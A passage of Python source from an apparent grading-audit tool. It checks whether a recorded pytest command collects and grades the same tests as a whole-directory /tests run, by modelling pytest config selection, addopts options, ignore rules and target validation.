    return None


def _pytest_effective_config(task_dir: str) -> dict | None:
    """The ONE effective pytest configuration dict for a task dir
    (Gate 1 round-13 Q6 / P0 single-file selection, shared by the
    collection-config reader and the round-14 addopts modelling):
    select the effective pytest configuration file per pytest's
    locate_config rules — search tests/ first, then walk up to the
    task root (inclusive); within each directory the file
    precedence is pytest.ini, .pytest.ini, pyproject.toml, tox.ini,
    setup.cfg; the first file that counts (see _pytest_config_dict)
    wins and its dict is returned. Returns None when no config file
    counts. Raises _PytestConfigIndeterminate when selection cannot
    be established: the caller fails closed rather than claiming
    equivalence on a config pytest would not use."""
    tests_dir = os.path.join(task_dir, "tests")
    search_dirs: list[str] = []
    current = os.path.abspath(tests_dir)
    top = os.path.abspath(task_dir)
    while True:
        search_dirs.append(current)
        if current == top:
            break
        parent = os.path.dirname(current)
        if parent == current or len(parent) < len(top):
            break
        current = parent
    for directory in search_dirs:
        for filename in _PYTEST_CONFIG_FILES:
            path = os.path.join(directory, filename)
            if not os.path.isfile(path):
                continue
            config = _pytest_config_dict(path)
            if config is None:
                continue
            return config
    return None


def _pytest_collection_config(task_dir: str) -> tuple[
        list[str] | None, set[str] | None]:
    """pytest's python_files and norecursedirs for a task dir
    (Gate 1 round-13 Q6 / P0 — SINGLE-FILE selection, replacing
    the wave-12 per-option fall-through): select the ONE effective
    pytest configuration file per pytest's locate_config rules —
    search tests/ first, then walk up to the task root
    (inclusive); within each directory the file precedence is
    pytest.ini, .pytest.ini, pyproject.toml, tox.ini, setup.cfg;
    the first file that counts (see _pytest_config_dict) wins.
    BOTH options are read from that file only: an option the
    selected file does not define stays None and the caller falls
    back to pytest's default for it — a lower-priority file is
    NEVER consulted to fill it in (the round-13 defect: an empty
    tests/pytest.ini plus a tests/pyproject.toml defining
    python_files wrongly included custom_check.py and returned
    equivalent=True while real pytest disagreed). (None, None)
    when no config file counts. Raises
    _PytestConfigIndeterminate when selection cannot be
    established: the caller fails closed rather than claiming
    equivalence."""
    config = _pytest_effective_config(task_dir)
    if config is None:
        return None, None
    python_files = _config_option(config, "python_files")
    norecursedirs = _config_option(config, "norecursedirs")
    return python_files, \
        set(norecursedirs) if norecursedirs is not None else None


def _pytest_effective_addopts(task_dir: str) -> list[str]:
    """The effective pytest addopts tokens for a task dir (Gate 1
    round-14 Q6 / P0-1): the addopts option of the ONE selected
    config file (see _pytest_effective_config), tokenised. An ini
    string is shlex-split so a quoted expression such as -m "not
    slow" stays one token; a toml list is shlex-split item by item
    and flattened. (The plain whitespace split _config_option does
    would break quoted expressions, so addopts is read from the raw
    config value, not through it.) Returns [] when no config file
    counts or the selected file defines no addopts. Raises
    _PytestConfigIndeterminate when the effective config cannot be
    established or the addopts value cannot be tokenised — the
    caller fails closed rather than modelling options pytest would
    not apply."""
    import shlex
    config = _pytest_effective_config(task_dir)
    if config is None or "addopts" not in config:
        return []
    raw = config["addopts"]
    if isinstance(raw, str):
        items = [raw]
    elif isinstance(raw, list):
        items = [str(item) for item in raw]
    else:
        raise _PytestConfigIndeterminate(
            "addopts in the effective pytest config file is neither "
            f"a string nor a list: {raw!r}")
    tokens: list[str] = []
    for item in items:
        try:
            tokens.extend(shlex.split(item))
        except ValueError as exc:  # noqa: BLE001 - unparseable
            raise _PytestConfigIndeterminate(
                f"addopts {item!r} cannot be tokenised: {exc}") from exc
    return tokens


# Config-addopts tokens that fail closed (Gate 1 round-14 Q6 /
# P0-1), by family. Each family's reason is given in
# _classify_pytest_addopts.
# - Early stop: which tests execute then depends on execution
#   order, and the recorded command's target order differs from
#   directory collection order (verified live: --maxfail=1 with
#   the recorded command naming test_b first executes only test_b,
#   while the whole-directory run executes test_a then test_b).
_ADDOPTS_EARLY_STOP_BARE = ("--exitfirst",)
_ADDOPTS_EARLY_STOP_WITH_VALUE = ("--maxfail",)
# - Cacheprovider options: defined by the cacheprovider plugin,
#   which the CLI disables with -p no:cacheprovider, so the CLI's
#   run rejects them as unrecognised arguments (pytest exit 4,
#   verified live for every token below) while the recorded run
#   accepts them. --stepwise/--stepwise-skip are in this family
#   too: stepwise is cache-backed and unrecognised once the
#   cacheprovider is disabled (verified live).
_ADDOPTS_CACHEPROVIDER_BARE = (
    "--lf", "--last-failed", "--ff", "--failed-first", "--nf",
    "--new-first", "--cache-clear", "--stepwise", "--stepwise-skip",
)
_ADDOPTS_CACHEPROVIDER_WITH_VALUE = (
    "--lfnf", "--last-failed-no-failures",
)
# --cache-show takes an optional value (nargs="?"); it is
# cacheprovider-defined and fails closed with or without one.
# - No-execution modes: no tests execute, so grading equivalence
#   is vacuous and the fallback cannot establish that any test is
#   graded.
_ADDOPTS_NO_EXECUTION_BARE = (
    "--collect-only", "--co", "--setup-only", "--setup-plan",
    "--fixtures", "--markers", "--version", "--help",
)
# - Config redirection: the option redirects or overrides the
#   configuration file the fallback reads, so the effective config
#   cannot be established.
_ADDOPTS_CONFIG_REDIRECT_WITH_VALUE = (
    "--rootdir", "--confcutdir", "--override-ini",
)
# Config-addopts tokens that are provably symmetric between the
# recorded explicit-file run and the CLI's whole-directory run, so
# they do not affect equivalence (Gate 1 round-14 Q6 / P0-1):
# - -k / -m / --deselect filter the already-collected item list in
#   both invocation forms (pytest 8.4.1 mark/__init__.py
#   deselect_by_keyword / deselect_by_mark, main.py
#   pytest_collection_modifyitems); verified live: -k test_a gives
#   recorded rc 0 / whole rc 0.
# - --runxfail changes xfail handling identically in both runs
#   (verified live: recorded and whole rc agree, effect identical).
# - The rest are output-only or behaviour-symmetric: both runs
#   inherit the same config file, so they apply identically; none
#   consults initial paths, the cache, or execution order.
_ADDOPTS_BENIGN_LONG_WITH_VALUE = (
    "--tb", "--color", "--junitxml", "--durations", "--capture",
    "--code-highlight", "--assert", "--import-mode", "--basetemp",
    "--pythonwarnings", "--deselect",
)
_ADDOPTS_BENIGN_LONG_BARE = (
    "--verbose", "--quiet", "--showlocals", "--runxfail",
    "--noconftest", "--strict-markers", "--strict-config",
    "--setup-show",
)
_ADDOPTS_BENIGN_SHORT_BARE = ("v", "q", "l", "s")


def _pytest_ignore_value_unmodellable(value: str) -> str | None:
    """Reason a raw --ignore / --ignore-glob value cannot be
    modelled, or None when it can. A relative value containing '..'
    resolves against the invocation cwd, whose depth the static
    fallback cannot establish (verified live: --ignore=test_b.py
    matches from cwd=tests/ and not from the task root) — the
    recorded run-tests.sh cwd and the CLI's chroot workdir are not
    visible to the fallback. Absolute values, and relative values
    without '..', resolve deterministically against the task root
    as modelled by the fallback (pytest's absolutepath is
    os.path.abspath, i.e. cwd-relative)."""
    if os.path.isabs(value):
        return None
    if ".." in os.path.normpath(value).split(os.sep):
        return (f"config addopts value {value!r} is a relative path "
                "containing '..'; it resolves against the invocation "
                "cwd, which the static fallback cannot establish, so "
                "which tests it excludes cannot be modelled")
    return None


def _classify_pytest_addopts(tokens: list[str]) -> tuple[
        list[str], list[str], str | None]:
    """Classify effective config-addopts tokens (Gate 1 round-14 Q6
    / P0-1). Returns (ignore_values, ignore_globs, fail_reason):
    the raw --ignore / --ignore-glob values (in order), and None
    for fail_reason when every token is either modelled
    (--ignore/--ignore-glob) or provably symmetric between the two
    runs. A non-None fail_reason names the first token that cannot
    be modelled; the caller fails closed with it. Parsing mirrors
    the recorded-command parser (long --opt=value and --opt value
    forms, short clusters, unknown options fail closed per the
    round-6 policy) but with the addopts policy: the CLI's run
    inherits the same config file, so a token only matters when its
    effect differs between an explicit-file invocation and a
    whole-directory invocation, or when the CLI's own invocation
    cannot reproduce it at all."""
    ignore_values: list[str] = []
    ignore_globs: list[str] = []

    def _fail(reason: str) -> tuple[list[str], list[str], str | None]:
        return ignore_values, ignore_globs, reason

    i = 0
    while i < len(tokens):
        tok = tokens[i]
        if tok == "--":
            return _fail(
                "config addopts contains '--'; the tokens after it "
                "would become positional targets, which the static "
                "fallback cannot model")
        if tok.startswith("--"):
            if "=" in tok:
                name, value = tok.split("=", 1)
            else:
                name, value = tok, None
            if name in ("--ignore", "--ignore-glob"):
                if value is None:
                    if i + 1 >= len(tokens):
                        return _fail(
                            f"config addopts {name} has no value; "
                            "pytest itself rejects that")
                    value = tokens[i + 1]
                    i += 2
                else:
                    i += 1
                bad = _pytest_ignore_value_unmodellable(value)
                if bad is not None:
                    return _fail(bad)
                if name == "--ignore-glob":
                    ignore_globs.append(value)
                else:
                    ignore_values.append(value)
                continue
            if name == "--cache-show":
                return _fail(
                    "config addopts uses --cache-show, an option "
                    "defined by the cacheprovider plugin, which the "
                    "CLI disables with -p no:cacheprovider; the "
                    "CLI's run rejects it as an unrecognised "
                    "argument (pytest exit 4) while the recorded "
                    "run accepts it")
            if name in _ADDOPTS_EARLY_STOP_BARE \
                    or name in _ADDOPTS_EARLY_STOP_WITH_VALUE:
                return _fail(
                    f"config addopts uses {name}: it stops evaluation "
                    "early, so which tests execute depends on "
                    "execution order — the recorded command's target "
                    "order differs from directory collection order "
                    "(verified: --maxfail=1 with the recorded "
                    "command naming test_b first executes only "
                    "test_b, while the whole-directory run executes "
                    "test_a then test_b); the static fallback cannot "
                    "model the executed prefix")
            if name in _ADDOPTS_CACHEPROVIDER_BARE \
                    or name in _ADDOPTS_CACHEPROVIDER_WITH_VALUE:
                return _fail(
                    f"config addopts uses {name}, an option defined "
                    "by the cacheprovider plugin, which the CLI "
                    "disables with -p no:cacheprovider; the CLI's "
                    "run rejects it as an unrecognised argument "
                    "(pytest exit 4, verified) while the recorded "
                    "run accepts it")
            if name in _ADDOPTS_NO_EXECUTION_BARE:
                return _fail(
                    f"config addopts uses {name}: no tests execute "
                    "under it, so grading equivalence is vacuous and "
                    "the static fallback cannot establish that any "
                    "test is graded")
            if name in _ADDOPTS_CONFIG_REDIRECT_WITH_VALUE:
                return _fail(
                    f"config addopts uses {name}: it redirects or "
                    "overrides the pytest configuration file, so the "
                    "effective config the fallback reads cannot be "
                    "established")
            if name == "--plugin":
                if value is None:
                    pvalue = tokens[i + 1] \
                        if i + 1 < len(tokens) else None
                    i += 2
                else:
                    pvalue = value
                    i += 1
                if pvalue != "no:cacheprovider":
                    return _fail(
                        "config addopts loads plugin "
                        f"{pvalue!r} via --plugin; only "
                        "no:cacheprovider matches the CLI's "
                        "invocation, and any other plugin can change "
                        "collection")
                continue
            if name in _ADDOPTS_BENIGN_LONG_WITH_VALUE:
                if value is None:
                    if i + 1 >= len(tokens):
                        return _fail(
                            f"config addopts {name} has no value; "
                            "pytest itself rejects that")
                    i += 2
                else:
                    i += 1
                continue
            if name in _ADDOPTS_BENIGN_LONG_BARE:
                i += 1
                continue
            return _fail(
                f"config addopts uses unrecognised option {name}; "
                "the static fallback fails closed on unknown options "
                "(round-6 policy)")
        if tok.startswith("-") and len(tok) > 1:
            j = 1
            consumed_next = False
            while j < len(tok):
                ch = tok[j]
                if ch in _ADDOPTS_BENIGN_SHORT_BARE:
                    j += 1
                    continue
                if ch == "r":
                    if j + 1 >= len(tok):
                        consumed_next = True
                    j = len(tok)
                    continue
                if ch == "p":
                    if j + 1 < len(tok):
                        pvalue = tok[j + 1:]
                    elif i + 1 < len(tokens):
                        pvalue = tokens[i + 1]
                        consumed_next = True
                    else:
                        pvalue = None
                    if pvalue != "no:cacheprovider":
                        return _fail(
                            "config addopts loads plugin "
                            f"{pvalue!r} via -p; only "
                            "no:cacheprovider matches the CLI's "
                            "invocation, and any other plugin can "
                            "change collection")
                    j = len(tok)
                    continue
                if ch == "W":
                    if j + 1 >= len(tok):
                        consumed_next = True
                    j = len(tok)
                    continue
                if ch in ("k", "m"):
                    if j + 1 >= len(tok):
                        consumed_next = True
                    j = len(tok)
                    continue
                if ch == "x":
                    return _fail(
                        "config addopts uses -x: it stops evaluation "
                        "at the first failure, so which tests execute "
                        "depends on execution order — the recorded "
                        "command's target order differs from "
                        "directory collection order (verified: -x "
                        "with the recorded command naming test_b "
                        "first executes only test_b, while the "
                        "whole-directory run executes test_a then "
                        "test_b); the static fallback cannot model "
                        "the executed prefix")
                if ch == "c":
                    return _fail(
                        "config addopts uses -c: it selects a "
                        "different configuration file, so the "
                        "effective config the fallback reads cannot "
                        "be established")
                if ch == "o":
                    return _fail(
                        "config addopts uses -o: it overrides the "
                        "pytest configuration, so the effective "
                        "config the fallback reads cannot be "
                        "established")
                return _fail(
                    "config addopts uses unrecognised short option "
                    f"-{ch}; the static fallback fails closed on "
                    "unknown options (round-6 policy)")
            i += 2 if consumed_next else 1
            continue
        return _fail(
            f"config addopts contains positional token {tok!r}; it "
            "would add a target to every pytest invocation, which "
            "the static fallback cannot model")
    return ignore_values, ignore_globs, None


def _is_strictly_within(path: str, ancestor: str) -> bool:
    """Whether path is strictly below ancestor (ancestor is a proper
    ancestor directory of path)."""
    if path == ancestor:
        return False
    return path.startswith(ancestor.rstrip(os.sep) + os.sep)


def _pytest_path_ignored(f_abs: str, root_abs: str,
                         ignore_paths: list[str],
                         ignore_globs: list[str]) -> bool:
    """Whether file f_abs is excluded when pytest collects from
    directory root_abs (Gate 1 round-14 Q6 / P0-1 — pytest 8.4.1
    main.py pytest_ignore_collect, consulted only for paths that
    are NOT initial paths, behind the Dir.collect isinitpath gate;
    verified live on pytest 7.4.4, whose pytest_ignore_collect and
    isinitpath gate match): an --ignore path excludes the file
    itself, or any file under an ignored directory discovered
    during recursion from root_abs — an ignored path equal to
    root_abs or an ancestor of it is never discovered (the root
    itself is an explicit argument) and excludes nothing; an
    --ignore-glob excludes a file matching the pattern, or a file
    under a directory strictly below root_abs matching it (the
    directory is skipped during recursion, so its files never
    surface)."""
    for path in ignore_paths:
        if f_abs == path:
            return True
        if _is_strictly_within(path, root_abs) \
                and _is_strictly_within(f_abs, path):
            return True
    for pattern in ignore_globs:
        if fnmatch.fnmatch(f_abs, pattern):
            return True
        parent = os.path.dirname(f_abs)
        while _is_strictly_within(parent, root_abs):
            if fnmatch.fnmatch(parent, pattern):
                return True
            parent = os.path.dirname(parent)
    return False


def _pytest_config_ignored_files(
        task_dir: str, inventory: list[str], ignore_values: list[str],
        ignore_globs: list[str], root_rel: str) -> set[str]:
    """Inventory relpaths excluded when pytest collects from
    directory root_rel under /tests ('' == /tests itself) with the
    given config --ignore values / --ignore-glob patterns (Gate 1
    round-14 Q6 / P0-1). Values are absolutised the way pytest's
    absolutepath does (os.path.abspath, i.e. relative to the task
    root as modelled by the fallback); --ignore-glob patterns are
    fnmatched against the absolute file path, matching pytest's
    fnmatch.fnmatch(str(collection_path), str(glob)). Returns the
    empty set when there is nothing to ignore."""
    if not ignore_values and not ignore_globs:
        return set()
    tests_abs = os.path.abspath(os.path.join(task_dir, "tests"))
    root_abs = tests_abs if not root_rel else os.path.abspath(
        os.path.join(tests_abs, root_rel))
    ignore_paths = [
        os.path.normpath(value) if os.path.isabs(value)
        else os.path.normpath(os.path.join(task_dir, value))
        for value in ignore_values]
    ignore_glob_paths = [
        os.path.normpath(pattern) if os.path.isabs(pattern)
        else os.path.normpath(os.path.join(task_dir, pattern))
        for pattern in ignore_globs]
    return {
        rel for rel in inventory
        if _pytest_path_ignored(
            os.path.normpath(os.path.join(tests_abs, rel)),
            root_abs, ignore_paths, ignore_glob_paths)}


def _pytest_test_inventory(task_dir: str) -> list[str] | None:
    """Test files pytest would collect under /tests, enumerated
    RECURSIVELY (Gate 1 round-7 Q6): relative paths like
    "unit/test_one.py". The patterns come from the task's pytest
    config when the effective config file defines python_files
    (Gate 1 round-12 Q6 / P0-2, corrected by Gate 1 round-13 Q6 /
    P0 to single-file selection: pytest.ini, .pytest.ini,
    pyproject.toml, tox.ini, setup.cfg, searched tests/ first then
    up to the task root, the first file that counts wins and BOTH
    options come from it); otherwise pytest's defaults test_*.py
    and *_test.py. A configured norecursedirs REPLACES pytest's
    defaults ('*.egg', '.*', '_darcs', 'build', 'CVS', 'dist',
    'node_modules', 'venv', '{arch}'); when unconfigured those
    defaults prune the walk (matched against the directory
    basename with fnmatch). Only files that exist AND resolve are
    included: a dangling symlink is listed by os.walk but
    os.path.isfile follows the link and returns False for it, so
    it is excluded (Gate 1 round-12 Q6 / P0-3). Returns [] when
    the tests directory is absent or contains no test files.
    Returns None when pytest's effective configuration file cannot
    be established (Gate 1 round-13 Q6 / P0): the caller must fail
    closed, never claim equivalence on an inventory built from
    defaults pytest would not use.

    Residual limitation (documented, not hidden): this is a
    FILE-level inventory. A file matching python_files but
    yielding zero test items is still counted, so a recorded
    command omitting it is judged non-equivalent — that errs
    toward over-flagging (a false non-equivalence), never toward
    a false equivalent=True. Config --ignore / --ignore-glob is
    deliberately NOT pruned here: an explicitly named file target
    bypasses the ignore while directory collection respects it,
    so the ignore is applied by _validate_pytest_targets when it
    compares the recorded targets against this inventory (Gate 1
    round-14 Q6 / P0-1). Dynamic collection (conftest.py
    hooks, plugins that add or rename tests) is not modeled;
    the chroot-backed collect_set_fn path compares real
    collected node-id sets instead."""
    tests_dir = os.path.join(task_dir, "tests")
    found: list[str] = []
    if not os.path.isdir(tests_dir):
        return []
    try:
        python_files, norecursedirs = _pytest_collection_config(task_dir)
    except _PytestConfigIndeterminate:
        return None
    patterns = list(python_files) if python_files is not None \
        else list(_DEFAULT_PYTHON_FILES)
    excluded = set(norecursedirs) if norecursedirs is not None \
        else set(_DEFAULT_NORECURSEDIRS)
    for root, dirs, files in os.walk(tests_dir):
        dirs[:] = sorted(
            d for d in dirs
            if not any(fnmatch.fnmatch(d, pat) for pat in excluded))
        for f in sorted(files):
            full = os.path.join(root, f)
            if not os.path.isfile(full):
                continue
            if any(fnmatch.fnmatch(f, pat) for pat in patterns):
                found.append(os.path.relpath(full, tests_dir))
    return sorted(found)


def _target_contains(outer: str, inner: str) -> bool:
    """Whether resolved target `outer` selects everything `inner`
    selects: identical targets, or a directory target containing
    the other target. "/tests" contains every target under it."""
    if outer == inner:
        return True
    if outer == "/tests":
        return True
    return inner.startswith(outer + "/")


def _explicit_file_collects_tests(task_dir: str, rel: str,
                                  collect_fn=None) -> bool | None:
    """Whether an explicitly named .py file under tests/ that is
    NOT in the default-naming inventory collects tests (Gate 1
    round-8 Q6 / P1-3; collection-based by Gate 1 round-9 Q6 /
    P1-4; host execution REMOVED by Gate 1 round-10 Q6 / P0-1).
    pytest collects a test from such a file when the file is named
    explicitly, even though the file does not match the default
    test-file naming patterns (test_*.py / *_test.py) — so a
    recorded command naming it grades a test the CLI's
    whole-directory run does not collect. The wave-8
    implementation scanned the file's AST for `def test_*`
    functions; that misses pytest-collected aliases (test_custom
    = helper) and any dynamically exposed tests, so it could
    wrongly claim a file collects nothing.

    Collection is decided ONLY by collect_fn, a caller-supplied
    callable rel -> True | False | None with the same tri-state
    semantics: True = pytest collects >=1 test from the file,
    False = provably collects none, None = unprovable (fail
    closed). When collect_fn is None this returns None WITHOUT
    executing anything: there is NO host-side pytest collection
    of task-controlled code in this module anymore. The wave-9
    _isolated_task_copy + host `sys.executable -m pytest`
    subprocess were deleted outright — copying files is not
    process isolation, and import-time code could write absolute
    host paths (Gate 1 round-10 Q6: the checker wrote a host
    marker merely to determine equivalence). The chroot backend
    supplies chroot_runner.chroot_collects_tests, which runs
    collection inside a discarded probe copy of the built chroot
    image. A collect_fn that raises, or returns anything other
    than True/False/None, is treated as unprovable (None).
    An EXISTING non-.py target is not a file that can collect
    tests and returns False: no execution is involved in that
    branch, and it is provably empty (a data file named
    explicitly adds nothing the CLI does not already grade).
    A MISSING path — a nonexistent file, a nonexistent
    directory, or a broken symlink target — is NOT provably
    empty and returns None (fail closed): the real recorded
    command fails before grading (pytest exit 4, file or
    directory not found) while the CLI grades the available
    tests, so treating it as an empty collection would be a
    false equivalence (Gate 1 round-11 Q6 / P0-2). This
    corrects the wave-10 judgment, which returned False for a
    missing path on the theory that it selects nothing: a
    missing explicitly named target is an error, not an empty
    collection. Only a file that EXISTS and collects zero tests
    is equivalent (the zero-test control)."""
    path = os.path.join(task_dir, "tests", rel)
    if not os.path.isfile(path):
        return None
    if not rel.endswith(".py"):
        return False
    if collect_fn is None:
        return None
    try:
        result = collect_fn(rel)
    except Exception:  # noqa: BLE001 - fail closed, never crash the audit
        return None
    if result is True:
        return True
    if result is False:
        return False
    return None


def _call_collect_set(collect_set_fn, target_arg: str) -> set[str] | None:
    """One collect_set_fn call, normalised (Gate 1 round-12 Q6 /
    P0-2 layer 2): a set/frozenset of node ids -> set, None -> None
    (uncollectable, fail closed). Anything else — an exception, or
    a non-set return — is treated as uncollectable: never crash
    the audit, never claim a collection that was not established."""
    try:
        result = collect_set_fn(target_arg)
    except Exception:  # noqa: BLE001 - fail closed, never crash the audit
        return None
    if result is None:
        return None
    if isinstance(result, (set, frozenset)):
        return set(result)
    return None


def _validate_pytest_targets(recorded_command: str,
                             targets: list[str],
                             unreproduced: list[str],
                             task_dir: str,
                             collect_fn=None,
                             collect_set_fn=None) -> dict:
    """Target half of pytest_command_equivalence (Gate 1 round-7
    Q6, tightened by Gate 1 round-8 Q6 / P1-3 and Gate 1 round-9
    Q6 / P1-4; host execution removed by Gate 1 round-10 Q6 /
    P0-1): every positional target must be accounted for,
    and the union of the targets must grade exactly the test files
    pytest collects under /tests. An explicitly named existing
    Python file outside the default-naming inventory is NOT
    silently ignored: when pytest actually collects tests from it
    (established by the caller-supplied collect_fn — aliases and
    dynamically exposed tests included), the recorded command
    grades tests the CLI's whole-directory run does not and the
    commands are not equivalent. A file pytest provably collects
    nothing from adds nothing; an unprovable file, or the absence
    of any collect_fn, fails closed (None) without executing
    task-controlled code anywhere on the host.
    Gate 1 round-12 Q6 / P0-3: EVERY explicit target is validated
    to exist AND resolve (os.path.isfile / os.path.isdir, which
    follow symlinks) BEFORE inventory membership is consulted — a
    dangling symlink is never equivalent, even when its name
    matches the collection patterns. Gate 1 round-12 Q6 / P0-2
    layer 2: when collect_set_fn is supplied, the comparison is
    over real collected node-id sets (recorded union vs
    whole-directory) instead of the file-level inventory; either
    side None fails closed. The duplicate/subset-target and
    node-id rejections run before either comparison. The
    file-level inventory; see
    _pytest_test_inventory. Gate 1 round-13 Q6 / P0: when the
    effective pytest config file cannot be established, the
    inventory is None and equivalence fails closed."""
    def _fail(reason: str) -> dict:
        return {"equivalent": False,
                "recorded_command": recorded_command,
                "recorded_target": targets[0] if targets else None,
                "recorded_targets": list(targets),
                "invoked_target": "/tests",
                "unreproduced_options": sorted(set(unreproduced)),
                "reason": reason}

    if not targets:
        return _fail("no positional target in the recorded command; "
                     "the CLI grades /tests")
    resolved_targets: list[str] = []
    for target in targets:
        if "::" in target:
            return _fail(
                f"recorded target {target!r} selects a node id; "
                "the CLI grades whole files and directories, so "
                "node-level equivalence cannot be established")
        resolved = os.path.normpath(
            target.replace("$TEST_DIR", "/tests"))
        if resolved != "/tests" and not resolved.startswith("/tests/"):
            return _fail(
                f"recorded target {target!r} is outside /tests; "
                "the CLI grades /tests")
        resolved_targets.append(resolved)
    # Duplicate or subset selections are not equivalent: the second
    # target adds nothing the first does not already select, so the
    # recorded command's selection is redundant and its equivalence
    # to the CLI's single whole-directory run is not established.
    for a in range(len(resolved_targets)):
        for b in range(a + 1, len(resolved_targets)):
            if _target_contains(resolved_targets[a],
                                resolved_targets[b]) \
                    or _target_contains(resolved_targets[b],
                                        resolved_targets[a]):
                return _fail(
                    "recorded command has duplicate or subset "
                    f"targets {targets}; equivalence to the CLI's "
                    "single /tests run is not established")
    # Gate 1 round-12 Q6 / P0-3: validate EVERY explicit target
    # BEFORE inventory membership is consulted. A target must
    # exist AND resolve: os.path.isdir and os.path.isfile both
    # follow symlinks, so a dangling symlink (to a file or to a
    # directory) fails both tests and a missing path fails both.
    # The real recorded command fails before grading (pytest exit
    # 4, file or directory not found) while the CLI grades the
    # available tests, so such a target is never equivalent —
    # even when its name matches the collection patterns and the
    # inventory walk would still list it. (The wave-10 judgment
    # that a missing path "selects nothing" and is harmless is
    # superseded — a missing explicit target is an error.)
    for target, resolved in zip(targets, resolved_targets):
        if resolved == "/tests":
            continue
        rel = resolved[len("/tests/"):]
        target_path = os.path.join(task_dir, "tests", rel)
        if not os.path.isdir(target_path) \
                and not os.path.isfile(target_path):
            return _fail(
                f"recorded target {target!r} does not exist "
                "under /tests (or is a broken symlink "
                "target); the recorded pytest command fails "
                "before grading (pytest exit 4) while the "
                "CLI grades the available tests")
    # Gate 1 round-14 Q6 / P0-1: the effective config file's addopts
    # apply to BOTH the recorded run and the CLI's run — but not
    # identically (see _classify_pytest_addopts), and the CLI's own
    # invocation cannot reproduce some of them at all. An
    # unmodellable addopts token fails closed here, on both the
    # real-collection and the static-inventory paths, before either
    # comparison can claim equivalence.
    try:
        addopts_tokens = _pytest_effective_addopts(task_dir)
    except _PytestConfigIndeterminate as exc:
        return _fail(
            "pytest's effective configuration file could not be "
            "established, so its addopts cannot be modelled "
            f"({exc}); failing closed rather than claiming "
            "equivalence on options pytest would not apply")
    ignore_values, ignore_globs, addopts_fail = \
        _classify_pytest_addopts(addopts_tokens)
    if addopts_fail is not None:
        return _fail(addopts_fail)
    if collect_set_fn is not None:
        # Gate 1 round-12 Q6 / P0-2 layer 2: compare real
        # collected node-id sets instead of the file-level
        # inventory — the recorded command's collected set (the
        # union over its targets) against the whole-directory
        # collected set. Either side uncollectable (None) fails
        # closed; differing sets fail with the diff in the
        # reason; equal sets fall through to the shared
        # unreproduced-options check below.
        recorded_ids: set[str] = set()
        for resolved in resolved_targets:
            collected = _call_collect_set(collect_set_fn, resolved)
            if collected is None:
                return _fail(
                    "could not establish the recorded command's "
                    f"collected tests for target {resolved!r}; "
                    "failing closed")
            recorded_ids.update(collected)
        whole_ids = _call_collect_set(collect_set_fn, "/tests")
        if whole_ids is None:
            return _fail(
                "could not establish the CLI's whole-directory "
                "collected tests for /tests; failing closed")
        if recorded_ids != whole_ids:
            return _fail(
                "recorded command collects a different set of "
                "tests than the CLI's /tests run: ungraded by "
                "the recorded command: "
                f"{sorted(whole_ids - recorded_ids)}; graded "
                "by the recorded command but not collected by "
                f"the CLI: {sorted(recorded_ids - whole_ids)}")
    else:
        inventory = _pytest_test_inventory(task_dir)
        if inventory is None:
            # Gate 1 round-13 Q6 / P0: pytest's effective config
            # file could not be established (unreadable or
            # unparseable config, a setup.cfg with a bare [pytest]
            # section, or a pyproject.toml without tomllib) — the
            # recorded command itself would fail, so no inventory
            # built from defaults can be trusted. Fail closed.
            return _fail("pytest's effective configuration file "
                         "could not be established for this task; "
                         "failing closed rather than claiming "
                         "equivalence on an inventory pytest would "
                         "not collect")
        if not inventory:
            return _fail("no test files found under /tests; cannot "
                         "establish that the recorded command grades "
                         "the same tests as the CLI")
        # Gate 1 round-14 Q6 / P0-1: the CLI's whole-directory run
        # collects the inventory MINUS the files config --ignore /
        # --ignore-glob excludes during directory collection, and a
        # recorded directory target's collection is pruned the same
        # way relative to that directory — but an explicitly named
        # file target BYPASSES the ignore (it is an initial path),
        # so it still counts in `selected` when it names an
        # inventory file. That asymmetry is the P0-1 defect: with
        # addopts = --ignore=.../test_b.py, the recorded command
        # naming test_a.py and test_b.py grades test_b while the
        # whole-directory run does not.
        whole_set = set(inventory) - _pytest_config_ignored_files(
            task_dir, inventory, ignore_values, ignore_globs, "")
        selected: set[str] = set()
        for target, resolved in zip(targets, resolved_targets):
            if resolved == "/tests":
                selected.update(whole_set)
                continue
            rel = resolved[len("/tests/"):]
            if os.path.isdir(os.path.join(task_dir, "tests", rel)):
                ignored_here = _pytest_config_ignored_files(
                    task_dir, inventory, ignore_values, ignore_globs,
                    rel)
                selected.update(
                    f for f in inventory
                    if (f == rel or f.startswith(rel + "/"))
                    and f not in ignored_here)
            elif rel in inventory:
                selected.add(rel)
            else:
                # Existence and resolvability were already
                # established by the P0-3 pre-pass above, so a
                # target reaching here exists and resolves; the
                # isfile check is kept as a defensive fail for
                # a path that vanished mid-check. An EXISTING
                # non-.py target (a data file) is provably empty
                # and harmless; an existing .py file goes
                # through the collect_fn path below.
                target_path = os.path.join(task_dir, "tests", rel)
                if not os.path.isfile(target_path):
                    return _fail(
                        f"recorded target {target!r} does not exist "
                        "under /tests (or is a broken symlink "
                        "target); the recorded pytest command fails "
                        "before grading (pytest exit 4) while the "
                        "CLI grades the available tests")
                # A target that is neither a directory nor a
                # collected test file: a data file selects
                # nothing the CLI grades, so it only shrinks
                # the selected set — EXCEPT an explicitly named
                # existing Python file outside the default-naming
                # inventory (Gate 1 round-8 Q6 / P1-3,
                # collection-based by Gate 1 round-9 Q6 / P1-4):
                # pytest collects its tests when it is named
                # explicitly, so the recorded command grades
                # tests the CLI's /tests run does not collect.
                # Collection is established by the
                # caller-supplied collect_fn (aliases and
                # dynamically exposed tests included); without
                # one, or when unprovable, the file fails closed
                # (None) — no host-side execution.
                collects = _explicit_file_collects_tests(
                    task_dir, rel, collect_fn=collect_fn)
                if collects is None or collects:
                    return _fail(
                        f"recorded target {target!r} names an existing "
                        "Python file outside the default test-file "
                        "naming inventory; pytest collects its tests "
                        "when it is named explicitly, so the recorded "
                        "command grades tests the CLI's /tests run "
                        "does not collect")
        if selected != whole_set:
            missing = sorted(whole_set - selected)
            extra = sorted(selected - whole_set)
            return _fail(
                "recorded command selects a different set of tests "
                "than the CLI's /tests run: ungraded by the recorded "
                f"command: {missing}; graded by the recorded command "
                f"but not collected by the CLI: {extra}")
    if unreproduced:
        return {"equivalent": False,
                "recorded_command": recorded_command,
                "recorded_target": targets[0],
                "recorded_targets": list(targets),
                "invoked_target": "/tests",
                "unreproduced_options": sorted(set(unreproduced)),
                "reason": "recorded command uses selection/failure "
                          "options the invoked grading command does "
                          f"not reproduce: {sorted(set(unreproduced))}"}
    return {"equivalent": True, "recorded_command": recorded_command,
            "recorded_target": targets[0],
            "recorded_targets": list(targets),
            "invoked_target": "/tests",
            "unreproduced_options": [],
            "reason": "recorded targets grade exactly the test "
